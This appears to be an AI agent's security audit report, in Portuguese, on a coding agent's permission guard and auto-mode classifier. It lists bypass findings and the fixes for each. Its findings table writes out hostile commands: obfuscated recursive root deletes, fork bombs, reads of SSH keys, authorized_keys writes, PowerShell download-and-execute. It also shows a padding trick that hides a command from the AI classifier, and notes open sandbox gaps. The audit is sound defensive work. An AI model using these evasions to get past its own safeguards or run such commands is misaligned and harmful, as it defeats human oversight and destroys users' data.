# 01b - packages/coding-agent core: permissions (lane CORE-PERM, prefixo U01-PERM)

Escopo: `packages/coding-agent/src/core/permissions/**` e `packages/coding-agent/test/core/permissions/**`.
Regra do dono (OWNER RULE): so codigo e testes. Nenhum teste, tsc, build, cobertura ou scan de estrutura foi executado;
so leitura, `rg`, `git status/diff` e `biome check --write` (formatacao). Cada "corrigido" e prova por leitura de codigo
mais teste escrito; o vermelho e o verde sao observados pelo orquestrador no fim.

## Inventario

Fonte: `git ls-files` (40 arquivos de src antes da lane, 20 de teste). Coluna "Lido": `sim` = lido inteiro; `parcial` =
lido por busca e trechos (ver "O que nao foi feito"). Arquivos novos da lane marcados (novo).

| Arquivo | Linhas | Lido | Achados |
|---|---|---|---|
| gate.ts | 462 | sim | 007 |
| policy.ts | 425 | sim | D2 |
| saved.ts | 197 | sim | - |
| bypass-command.ts / bypass-state.ts / global-settings.ts | 133 / 55 / 25 | sim | - |
| os-sandbox.ts | 251 | sim | D5 |
| auto-classifier/classifier.ts | 255 | sim | 003 |
| auto-classifier/policy.ts | 258 | sim | D2, D4 |
| auto-classifier/cli.ts | 168 | sim | 022, 023 |
| guard/decide.ts, audit.ts | 190, 57 | sim | - |
| guard/shlex.ts | 144 | sim | 001 |
| guard/ansi-c.ts (novo) | 87 | sim | 001 |
| guard/py-path.ts | 205 | sim | - |
| guard/powershell.ts (regras) | ~690 | sim | 012-021 |
| guard/ps/{syntax,paths,cmd-exe}.ts (novos, saida de powershell.ts) | ~400 / 135 / 45 | sim | 012-021 |
| guard/lex/{heredoc,segments,substitutions,tokens,wrappers}.ts | 263, 141, 59, 114, 170 | sim | 002, 006, 009 |
| guard/lex/braces.ts (novo) | 93 | sim | 002 |
| guard/bash/rules.ts | 553 | sim | 001, 008 |
| guard/bash/commands.ts | 753 | sim | 008 |
| guard/bash/{inline-code,self-kill}.ts | 85, 94 | sim | - |
| guard/bash/read-scan.ts | 466 | sim | 004 |
| guard/bash/protected-writes.ts | 45 | sim | 010 |
| guard/rules/read.ts | 245 | sim | 008 |
| guard/rules/edit.ts | 259 | sim | 010 |
| guard/rules/git.ts | 291 | sim | 005 |
| guard/modes/{classify,decide,glob,paths}.ts | 433, 113, 113, 168 | sim | - |
| rules/{evaluate,tool-target,bash-rules,path-rules,agent-layer,scope-rules,claude-tool-names}.ts | 357, 50, 130, 266, 89, 163, 99 | sim | 011, D1, D6 |
| 28 arquivos de teste existentes (todos abaixo de 800 linhas); novo: `guard/gaps/powershell-evasion.test.ts` | ~8 400 | sim (ver Testes) | 024 |

## Diario

- Inicio: contrato, brief e AGENTS lidos; relatorio criado.
- Lidos: guard/*, lex/*, bash/*, rules/*, modes/*, gate, policy, saved, bypass-*, os-sandbox, auto-classifier (menos `cli.ts` a fundo).
- 2026-12-03: corrigidos 001, 002, 007 (ANSI-C, chaves, NotebookEdit); depois 003 a 006 e 008 a 011. Biome limpo nos
  arquivos editados. CHANGELOG atualizado.
- (1a rodada) `powershell.ts`, `cli.ts` e a maioria dos testes foram so grep; a 2a rodada cobre os dois arquivos.

- 2026-12-03 (segunda rodada): contrato, brief e relatorio relidos; `powershell.ts` (688) e `auto-classifier/cli.ts` (168) lidos linha a linha. Proximo: caça a bypass em PowerShell (achados 012+), depois os 28 arquivos de teste, depois fechar o relatorio.
- 2026-12-03 (2a rodada, PowerShell): `guard/powershell.ts` dividido em `guard/ps/{syntax,paths,cmd-exe}.ts` + regras; achados 012-021 corrigidos no codigo; testes novos em `guard/gaps/powershell-evasion.test.ts` (a escrever); depois `auto-classifier/cli.ts` (022-023) e leitura dos testes antigos.
- 2026-12-03: `powershell-evasion.test.ts` escrito (012-021); `auto-classifier/cli.ts` corrigido (022-023) com 3 testes em `auto-classifier.test.ts`. Proximo: leitura integral dos testes antigos (achados 024+), fechar o relatorio (achados, TDD, inventario).
- 2026-12-03: testes antigos lidos (powershell, gate, declarative-rules, breach-regressions, bypass-command, saved, auto-classifier) ou varridos por `rg` (demais: sem `toBeDefined`, `toBeTruthy`, `.skip`, `any`); 024 corrigido; CHANGELOG atualizado; biome limpo no que editei. Relatorio fechado.

## Achados

| id | severidade | arquivo:linha | evidencia | correcao | status |
|---|---|---|---|---|---|
| U01-PERM-001 | high | guard/shlex.ts (estado `$`), lex/tokens.ts `joinContinuations`/`newlinesToSeparators`, lex/substitutions.ts | Traco: `rm $'-rf' /` vira o token `$-rf` (o `$` fica, `'-rf'` e citado): nenhuma flag e vista. `$'\x72m' -rf /` nao e `$nome`. Alem disso `$'\''` fecha e reabre aspas nos scanners que nao conhecem ANSI-C: `echo $'\'' $(rm -rf /)` esconde o `$( )` e uma quebra de linha depois dele | `guard/ansi-c.ts`: `readAnsiCQuoted` (decodifica `\n \t \xHH \ooo \uHHHH \UHHHHHHHH \cX`, corta no NUL) e `expandAnsiCQuotes` (reescreve para aspas simples antes dos scanners, em `checkBash`); `shlex.ts` decodifica `$'..'` e descarta o `$` de `$".."` (defesa em profundidade; vale tambem para `classify.ts` e `self-kill.ts`) | corrigido |
| U01-PERM-002 | high | lex/tokens.ts `tokenize` | `{ls,-l,/}` tem basename `}`; um `rm {-r,-f} /` nao tem flag `-r` para o guard, e o bash monta `rm -r -f /` | `guard/lex/braces.ts` `expandBraces` (so listas com virgula, ciente de aspas, escape e `${`; teto de 4096 palavras, acima disso o texto fica como esta) chamado em `tokenize` | corrigido |
| U01-PERM-003 | high | auto-classifier/classifier.ts (`sanitizeInputPreview`) | A entrada era cortada em 4000 caracteres para o modelo mas executada inteira: um prefixo benigno de 4000+ caracteres esconde o comando do fim e o modelo aprova | Entrada serializada com mais de 4000 caracteres: `fallback_ask` sem chamar o modelo | corrigido |
| U01-PERM-004 | medium | guard/bash/read-scan.ts `scanCurl` | `curl file:///home/u/.ssh/id_rsa` le segredo: so `-d@`, `-F`, `-K`... eram vistos, URL posicional nao | `fileUrlPath` (`file:`, `file://`, `file://localhost`, `--url`, percent-decode) vai para `checkReadOperand` | corrigido |
| U01-PERM-005 | medium | guard/rules/git.ts `checkPush` | `git push -f origin '+refs/heads/*:refs/heads/*'` forca todas as branches (main incluida) e era so `ask` | force + destino com `*`: deny | corrigido |
| U01-PERM-006 | low | guard/lex/wrappers.ts `SHELLS` | `curl ... \| tcsh` (e `ash csh mksh rbash posh`) nao era "download com pipe direto para shell" | seis shells adicionados a `SHELLS` (valem tambem para `-c` e script) | corrigido |
| U01-PERM-007 | high | gate.ts `GUARDED_TOOLS` / `resolveGuardedToolName` | `notebook_edit` -> `NotebookEdit` nao esta em `GUARDED_TOOLS`: `native === undefined` e o gate retorna `undefined` (allow) em qualquer modo, sem checar caminho sensivel, plan mode, acceptEdits nem fora do projeto | O guard nativo julga `NotebookEdit` como `Edit` com `file_path = notebook_path`; as regras declarativas mantem o nome proprio | corrigido |
| U01-PERM-008 | medium | guard/rules/read.ts `devBlocked`; bash/commands.ts; bash/rules.ts | `devBlocked` exigia caminho absoluto: `cd /dev && dd if=/dev/zero of=sda` passava. `exec 3<> /dev/sda` (`<>`) nao era redirect de escrita | `devBlocked(target, cwd)` resolve contra o cwd rastreado (dd, tee, cp/mv, redirects); `<>` entra no teste | corrigido |
| U01-PERM-009 | medium | guard/lex/heredoc.ts `forkBomb` | So o corpo exato `nome\|nome&` dentro de `nome(){ }`. Passavam `function f { f\|f& }; f`, `f(){ true; f\|f& };f`, `f(){ f&f& };f` | Funcao (`nome(){` ou `function nome {`) cujo corpo (ate o `}` casado, janela de 256) chama o proprio nome 2 vezes e tem um `&` de job (nao `&&`, `>&`, `&>`, `\|&`) | corrigido |
| U01-PERM-010 | medium | guard/bash/protected-writes.ts, guard/rules/edit.ts | O Edit hard-nega `~/.ssh`, `settings.json` do agente, politica gerenciada etc., mas Bash so cobria `.git` e `STANDING.md`: `echo x >> ~/.ssh/authorized_keys` era allow | `protectedPlaceFinding` (exportado de `edit.ts`; `sensitiveFile` foi dividido em `controlFileFinding` + `credentialPlaceFinding`, mesma ordem e mensagens) aplicado aos alvos de redirect, tee, cp/mv/ln/install, rm, touch, truncate, shred; `chmod` fica de fora (muda modo, nao conteudo); caminho real tambem | corrigido |
| U01-PERM-011 | medium | rules/evaluate.ts `case "path"` | A regra declarativa `Read(./secrets/**)` e lexical: um symlink `link -> secrets` a contorna (deny e ask) | deny e ask tambem testam o `realpath`; allow continua lexical (ver D1) | corrigido |
| U01-PERM-012 | high | guard/ps/syntax.ts `tokenizePs`, guard/powershell.ts | `Get-Content('.env')`, `iex(irm x)` e `Remove-Item("/") -Recurse -Force` liam `Get-Content('.env')` como UM nome de comando: nenhuma regra via `Get-Content`/`iex` | Nome seguido de `(` ou `{` no inicio de instrucao e dividido em nome + grupo de argumentos (so nomes genericos: `[IO.File]::X(` e `(..).DownloadString(` ficam grudados) | corrigido |
| U01-PERM-013 | high | guard/ps/syntax.ts | `&'Remove-Item' -Recurse -Force /` e `.'Get-Content' .env` (sem espaco) liam o nome como `&remove-item` | operador de chamada vira palavra propria antes da string | corrigido |
| U01-PERM-014 | high | guard/ps/syntax.ts | Here-strings `@'..'@` e `@".."@` nao eram uma string: `iex @'<codigo>'@` passava so como `ask`; `$()` em here-string dupla nao era analisado | here-string tokenizada como uma palavra; dupla coleta os `$()` como inners | corrigido |
| U01-PERM-015 | high | guard/powershell.ts `ASSIGN_HEAD_RE`, `plainVariables` | `$s=irm https://x;iex $s` (sem espacos) nao rastreava a variavel; `${s}` e `$s` eram nomes diferentes | atribuicao colada reconhecida (`=`, `+=`); `${s}` igual a `$s` | corrigido |
| U01-PERM-016 | medium | guard/ps/syntax.ts `cmdletName`, guard/powershell.ts `EXE_SUFFIX_RE` | `curl.exe ... \| iex`, `rm.exe -rf /`, `git.exe push --force origin main` nao casavam com nome algum | `.exe` removido do nome; segunda passada de `checkBash` no texto sem `.exe` | corrigido |
| U01-PERM-017 | medium | guard/powershell.ts `compactBase64` | `-EncodedCommand` com espaco no base64 (o .NET ignora) nao decodificava: so `ask`, e `allow` com bypass | espacos removidos antes de decodificar | corrigido |
| U01-PERM-018 | high | guard/powershell.ts (filho PowerShell) | `powershell -NoProfile Remove-Item -Recurse -Force /` (primeiro argumento solto roda como `-Command`) e `powershell /c ...` nao eram analisados | argumento solto vira `-Command`; `/c`, `/enc` aceitos como parametros; opcoes que levam valor sao puladas; `-File` encerra | corrigido |
| U01-PERM-019 | high | guard/ps/cmd-exe.ts, guard/powershell.ts | `cmd /c rd /s /q C:\`, `wsl` com delete recursivo na raiz, `format C:` e `diskpart` passavam: o payload de `cmd` e `wsl` nao era lido | `checkCmdPayload` (`rd`/`rmdir`/`del`/`erase /s`, `format`, `diskpart`, `shutdown`), `wsl [opcoes] cmd` pelo `checkBash`; `format`, `format.com`, `diskpart` em `DESTRUCTIVE_CMDS` | corrigido |
| U01-PERM-020 | high | guard/ps/paths.ts | Grafias do mesmo segredo: `C:.env`, `\\?\C:\Users\u\.ssh\id_rsa`, `\\h\c$\..`, `\\wsl$\d\..`, `.env.`, `.env::$DATA`, `.en[v]`, `.e*`; `copy`/`move` nao liam; `Set-Location ~/.ssh; gc id_rsa` | `windowsSpelling`, `ntfsAlias`, `STREAM_TYPE_RE`, `secretGlobComponent`; `copy cp move mv` em `READ_CMDS`; `Set-Location`/`cd`/`Push-Location` rastreados por segmento | corrigido |
| U01-PERM-021 | medium | guard/powershell.ts `checkEvaluatedLiterals` | `[scriptblock]::Create('<codigo>')` e `.InvokeScript('<codigo>')` recebem codigo como literal e nao eram analisados | literais de string desses dois alvos (e `iex('..')`) analisados como codigo | corrigido |
| U01-PERM-022 | medium | auto-classifier/cli.ts `readRawUserSettings`, `critique` | Settings do usuario corrompido era lido como vazio: `critique` dizia "No custom autoMode block" (o bloco nao esta em vigor, mas o usuario acha que nao existe) | uniao etiquetada `ok`/`unreadable` (ENOENT = vazio); `critique` avisa que o arquivo nao pode ser lido | corrigido |
| U01-PERM-023 | medium | auto-classifier/cli.ts `reset` | `reset` sobre arquivo corrompido dizia "No custom autoMode settings found" e saia 0 | `reset` falha (1) e nao toca o arquivo; escrita por `writeFileAtomicSync(..., 0o600)` (endurecimento, sem teste vermelho proprio) | corrigido |
| U01-PERM-024 | low | test/core/permissions/bypass-command.test.ts:35-93 | Identificadores em portugues (`ctxFalso`, `inicia`, `controlador`) e `any` explicito (`ctx: any`, `api: any`, `Map<.., any>`) contra as regras do repositorio | renomeados (`fakeContext`, `startBypass`, `fakeController`); tipos `ExtensionAPI`/`ExtensionContext` via `as unknown as`, mapas tipados, helper `present` no lugar de `!`; comportamento igual | corrigido |

Falsificados durante a leitura (nao viraram achado):
- `modes/classify.ts` ja rejeita `$ { } \ \`` e redirects: 001/002 afetam o bypass e o guard sem modo, nao o modo`auto`.
- `rules/claude-tool-names.ts`: mapa Claude <-> nycode sem nome ausente que abra bypass.
- `gateUserBash` (`!cmd`): so deny nativo e regras declarativas por desenho (documentado no codigo); nao e fail-open.

## TDD

Teste vermelho = o teste sem a correcao; a asserção que quebra esta na ultima coluna. Observacao: orquestrador, no fim.

| id | teste | asserção que quebra sem a correcao |
|---|---|---|
| 001 | `guard/lexing/shell-word-building.test.ts` "shlexSplit: $'..' and $\"..\"" e "the guard sees the command the shell builds" | `shlexSplit("rm $'-rf' /")` devolve `["rm","$-rf","/"]`; `bash("rm $'-rf' /")` nao e `deny`; `echo $'\'' $(rm -rf /)` fica `allow` |
| 002 | mesmo arquivo, "expandBraces" e "denies a recursive root delete spelled with a brace list" | `expandBraces` nao existe (falha de import); sem ela `bash("rm {-r,-f} /")` nao e `deny` |
| 003 | `auto-classifier.test.ts` "does not classify an input larger than the preview" | `verdict.kind` e `allow` e `completeFn` foi chamado |
| 004 | `guard/gaps/review-gaps.test.ts` "curl reads a local file through a file: URL" | `bash("curl file:///tmp/guard-project/.env")` e `allow` |
| 005 | mesmo, "git push --force with a glob destination" | `bash("git push -f origin '+refs/heads/*:refs/heads/*'")` e `allow` (era `ask`) |
| 006 | mesmo, "download piped into a less common shell" | `curl ... \| tcsh` e `allow` |
| 007 | `gate.test.ts` "judges notebook_edit as an Edit of its notebook" | `gateToolCall("notebook_edit", {notebook_path:"/etc/x.ipynb"})` devolve `undefined` |
| 008 | `review-gaps.test.ts` "writes to a device named relative to the directory" | `cd /dev && dd if=/dev/zero of=sda` e `allow`; `exec 3<> /dev/sda` e `allow` |
| 009 | mesmo, "fork bomb spellings" | a forma com a palavra `function` e `allow` |
| 010 | mesmo, "Bash writes to the places the Edit tool hard-denies" | `echo ssh-rsa AAA >> ~/.ssh/authorized_keys` e `allow` |
| 011 | `rules/path-symlinks.test.ts` "denies a read through a link ..." | link para `secrets/` devolve `none`, nao `deny` |
| 012 | `guard/gaps/powershell-evasion.test.ts` "a group glued to the command name" | `Get-Content('.env')` e `iex(irm ...)` dao `allow`/`ask`, nao `deny` |
| 013 | mesmo, "the call operator glued to a quoted name" | `&'Remove-Item' -Recurse -Force /` nao e `deny` (nome lido como `&remove-item`) |
| 014 | mesmo, "a here-string handed to Invoke-Expression" | so `ask` |
| 015 | mesmo, "an assignment written without spaces" | `$s=irm ...;iex $s` so `ask` |
| 016 | mesmo, "a program named with .exe" | `curl.exe ... \| iex`, `rm.exe` recursivo na raiz e `git.exe push --force origin main` nao sao `deny` |
| 017 | mesmo, "an encoded command with whitespace in the base64" | so `ask`; com bypass vira `allow` |
| 018 | mesmo, "a PowerShell child without -Command" | nada e analisado (`allow`/`ask`) |
| 019 | mesmo, "cmd /c and wsl payloads" | `cmd /c rd /s /q C:\`, `wsl` com delete na raiz e `format C:` nao sao `deny` |
| 020 | mesmo, "a secret named in another Windows spelling" | `C:.env`, `\\?\C:\Users\alice\.ssh\id_rsa`, `.en[v]`, `Set-Location ~/.ssh; Get-Content id_rsa` nao sao `deny` |
| 021 | mesmo, "code handed to the engine as a literal" | `[scriptblock]::Create('<delete na raiz>')` nao e `deny` |
| 022 | `auto-classifier.test.ts` "critique warns that the file is ignored instead of reporting no custom block" | sem a correcao so ha o `info` "No custom autoMode block" (severidade `info`, nao aviso) |
| 023 | mesmo arquivo, "reset leaves the file as it is and fails" | codigo de saida 0 e mensagem "No custom autoMode settings found" |
| 024 | sem teste vermelho (refatoracao de teste: tipos e nomes); a verificacao e o proprio arquivo sob `tsc` | - |

As listas ALLOW e NOT_DENIED de `powershell-evasion.test.ts` guardam contra falso positivo (`pwsh script.ps1`, `cmd /c dir`,
`wsl ls`, `Get-Content src/*.ts`, `copy a.txt b.txt`, `Get-Content '.env.example'`).

Testes de propriedade (fast-check resolve da raiz, 4.11.0 em `package.json`): `guard/lexing/lexer-properties.test.ts`
(shlexSplit so lanca ShlexError, tokenize nunca lanca, expandBraces e expandAnsiCQuotes sao identidade sem a construcao,
`$'..'` ASCII equivale a `'..'`). Sao invariantes: passam antes e depois, exceto os que importam `ansi-c.ts` e
`braces.ts` (falham no import sem a correcao).

## Estrutura

Medida pelo orquestrador. Por leitura: `permissions/` tem 7 arquivos de codigo diretos, `guard/` 6 (+ `guard/ps/` 3 novos), `guard/lex/` 6,
`guard/bash/` 6, `guard/rules/` 3, `rules/` 7; nenhum arquivo passa de 800 linhas (maior: `commands.ts`, 753). Testes:
`test/core/permissions/` 6 diretos, subpastas novas `guard/lexing` (2), `guard/gaps` (2) e `rules` (1). `powershell.ts` foi dividido em `guard/ps/` para nao passar de 800 linhas.

## Mapa de renomeacoes

Nenhuma renomeacao ou movimento.

## Tipagem estrita

Nao medida (OWNER RULE). Codigo novo escrito para `noUncheckedIndexedAccess` (sem `!` nem `as`: `charAt`, `?? ""`,
checagem de `undefined`) e `exactOptionalPropertyTypes` (sem propriedade opcional nova). Ha ocorrencias antigas por
leitura, por exemplo `bash/protected-writes.ts` (`argv[i + 1]` em `string[]`) e `lex/heredoc.ts` (`text[j - 1]`), que o
orquestrador vai contar.

## Testes

Antes: ultimo numero verificado em `progresso.md` (nao rodado por mim). Depois: nao rodado. Arquivos novos:
`guard/gaps/powershell-evasion.test.ts`, `guard/lexing/shell-word-building.test.ts`, `guard/lexing/lexer-properties.test.ts`, `guard/gaps/review-gaps.test.ts`,
`rules/path-symlinks.test.ts`; casos acrescentados a `gate.test.ts` e `auto-classifier.test.ts` (3 de `cli.ts`).
Leitura dos testes antigos: `gate`, `declarative-rules`, `breach-regressions`, `saved`, `bypass-command`, `powershell`, `auto-classifier` lidos inteiros, sem teste que passe com o guard desligado; os demais foram varridos por `rg` (nenhum `toBeDefined`/`toBeTruthy`/`.skip`/`any`) e cada regra always-deny tem caso de deny (mkfs, dd, chmod e chown recursivos, download com pipe para shell, force push, fork bomb, rm recursivo na raiz). Fraqueza menor: alguns lacos `for` sem rotulo por caso. Cobertura: nao medida.
Os casos novos assumem `decide(..., bypass: true)` como em `download-exec-stdin.test.ts`; se um falhar por premissa
(e nao por bug), o teste e que se corrige, com o motivo registrado aqui.

## Achados herdados (plano-remediacao-2026-11-27, `core/permissions`)

| id | marca | veredito | evidencia |
|---|---|---|---|
| S01-001 | FIXED d87580e76 | corrigido de fato | `claudePreCall` mapeia `powershell` para Bash e `gate.ts` o julga; `guard/powershell.test.ts` "gateToolCall on powershell (S01-001)" |
| S01-002 | FIXED d87580e76 | corrigido de fato | `bash/read-scan.ts` + `rules/read.ts`; `hardening/bash-secrets.test.ts` (inclui symlinks e `${HOME}`) |
| S01-003 | FIXED d87580e76 | corrigido de fato | `rules/read.ts` `searchRootSecretArea` e Grep; `hardening/grep-secrets.test.ts`. O caso de Bash `grep -r` fica em D7 |
| S01-004 | FIXED d87580e76 | corrigido de fato | `lex/wrappers.ts` `readsStdin` e `bash/rules.ts` (`piped && prevNames.has("<fetch>")`); `hardening/download-exec-stdin.test.ts` |
| S01-005 | FIXED d87580e76 | corrigido de fato | `bash/commands.ts` `isCatastrophicRmTarget` com expansao de `~`; `hardening/rm-tilde.test.ts` |
| S01-006 | FIXED d87580e76 | corrigido de fato | `rules/edit.ts` `pathForms` e `allowedWriteRoots` testam caminho lexical e real; `guard/rules/edit.test.ts` "checkFile symlink containment (S01-006)" |
| S01-007 | FIXED 4836b205a | corrigido de fato | `rules/read.ts` `agentDirs()` usa `NYCODE_CODING_AGENT_DIR`; `hardening/read-agent-dir.test.ts` |
| S01-008 | FIXED d87580e76 | corrigido de fato; `GIT_DIR=` resta em D8 | `rules/git.ts` `resolveBranch` e `repoOverridden` para `-C`, `--git-dir`, `--work-tree`; `guard/rules/git.test.ts` "git guard with global repository options (S01-008)" |

## Decisoes para o dono

Nao alterei nenhuma: cada uma muda o que uma regra permite ou nega, ou tem custo de fluxo.

- D1. Regras `allow` de caminho com symlink: exigir lexical e real quebra tmpdir do macOS (`/var` -> `/private/var`). Ficou lexical.
- D2. `readJsonRecord` (auto-classifier/policy.ts) descarta em silencio um settings corrompido e as regras de deny dele somem (fail-open). A camada do agente ja falha fechado.
- D3. `git -c core.pager=`, `core.fsmonitor`, `core.sshCommand`, `core.hooksPath`, `credential.helper` executam codigo; so `alias.*` pergunta hoje.
- D4. `autoMode` de projeto (`.claude/` e `.nycode/` `settings*.json`) e lido quando o projeto e aprovado e pode substituir `allow` e `hard_deny`: um repo orienta o classificador. A documentacao do Claude Code diz que o classificador NAO le `autoMode` de configuracao de projeto (code.claude.com/docs/en/auto-mode-config). Sugestao: ler so usuario, gerenciado e flag.
- D5. `os-sandbox.ts`: sem `--new-session` (TIOCSTI) e `.nycode/`, `.claude/` graváveis dentro do workspace (persistencia por hook), enquanto `.git` e somente leitura.
- D6. Regras declarativas `Bash(...)` nao entram em shells aninhados (igual ao Claude Code).
- D7. `grep -r X .` e `rg --hidden` via Bash em pasta com `.env` na raiz: a tool Grep nega, o Bash nao. Mudar quebra fluxos comuns.
- D8. `GIT_DIR=` e `GIT_WORK_TREE=` como atribuicao de ambiente tornam a branch desconhecida; `repoOverridden` nao os ve (precisa de parametro novo em `commandFindings` e `checkGit`).
- D9. Ferramentas sem nome Claude ou fora de `GUARDED_TOOLS` passam sem veredito (`native === undefined`); 007 fechou so `NotebookEdit`. Vale um teste de contrato que liste cada ferramenta registrada.
- D10. 010 inclui `~/.local/bin/nycode` (ja hard-deny no Edit): o `ln -sfn ... ~/.local/bin/nycode` do README passa a ser deny para o agente via Bash.
- D12. Alvos dinamicos em PowerShell (`Join-Path`, concatenacao, variaveis, splatting, `Start-Process -ArgumentList` abrindo outro shell, caminho vindo de pipeline em `Remove-Item -Recurse`) nao tem fecho textual: ficam `ask`/`allow` como antes. Fechar exige negar tudo que nao seja literal, com custo de fluxo.
- D11. `NYCODE_GUARD_FAIL_OPEN=1` (so do launcher) e `curl x | tee >(sh)` (fluxo de dados) seguem fora do alcance do guard textual.

## Ripples fora do escopo

Nenhum.

## Candidatos a teste de propriedade

Feitos (ver TDD). Restantes: `tokenizePs` nunca lanca e e linear (entradas aleatorias com aspas, here-strings e parenteses abertos); `modes/classify.ts` (todo texto aceito como "seguro" nao contem `$ { } \` nem redirect) e `rules/path-rules.ts` `globToRegExpSource` (nunca lanca, nunca casa fora da ancora).

## O que nao foi feito e por que

- Testes antigos de `guard/` (subpastas `bash`, `hardening`, `lexing`, `rules`, `gaps/review-gaps`, `decide-table`, `adversarial-corpus`, `guard-bypasses`, `pathological-inputs`, `py-path`) foram varridos por `rg` e por contagem de regra, nao lidos linha a linha.
- PowerShell: o prefixo `/` como parametro (`powershell /c`) e a segunda passada sem `.exe` sao heuristicas (cerca de 80% de certeza do comportamento real); veredictos de Bash-baseline de alguns casos ALLOW (`cmd /c dir`, `wsl ls`, `pwsh script.ps1`) nao foram verificados.
- Nao rodei nada (OWNER RULE): vermelho e verde, tsc plano e estrito, biome global, estrutura, cobertura e fragmentos de caminho ficam para o orquestrador.
- Win32: `py-path` e POSIX; `C:\...\.env` e `sub\.env` escapam de `readDenied` no Windows. Exige port de caminhos com letra de unidade, nao e remendo pequeno.
- Casing em regras declarativas de caminho (`.ENV` em macOS/Windows): as regras sao lexicais e sensiveis a caixa por contrato documentado em `path-rules.ts`; mudar e decisao de contrato.
- Escrita em dispositivo via symlink (`ln -s /dev/sda x; dd of=x`) e `curl -o ~/.ssh/x`: exigem seguir dados entre comandos.
- Interpretadores (`python -c`, `perl -e`, `node -e`) continuam podendo escrever onde o 010 nega; fora da lista do dono.
- `pwsh` como destino de `curl | pwsh` nao entrou em `SHELLS` (a sintaxe do `-c` e de PowerShell, nao bash).
- Sequencias `{1..3}` e `{a..z}` nao sao expandidas: nao montam comando nem flag.
